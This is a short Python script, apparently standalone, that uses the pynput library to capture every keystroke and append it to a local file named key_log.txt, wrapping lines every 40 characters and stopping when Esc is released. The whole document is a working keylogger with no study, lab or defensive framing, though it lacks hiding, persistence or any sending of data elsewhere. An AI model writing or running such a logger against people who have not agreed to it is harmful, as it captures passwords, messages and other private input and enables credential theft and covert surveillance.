from pynput import keyboard

log_file = "key_log.txt"
char_limit = 40  # characters per line before adding newline
char_count = 0   # keeps track of how many chars written

def on_press(key):
    global char_count
    try:
        k = key.char
    except AttributeError:
        k = f"[{key}]"

    with open(log_file, "a") as f:
        f.write(k)
        char_count += 1

        
        if char_count >= char_limit:
            f.write("\n")
            char_count = 0

def on_release(key):
    if key == keyboard.Key.esc:
        return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
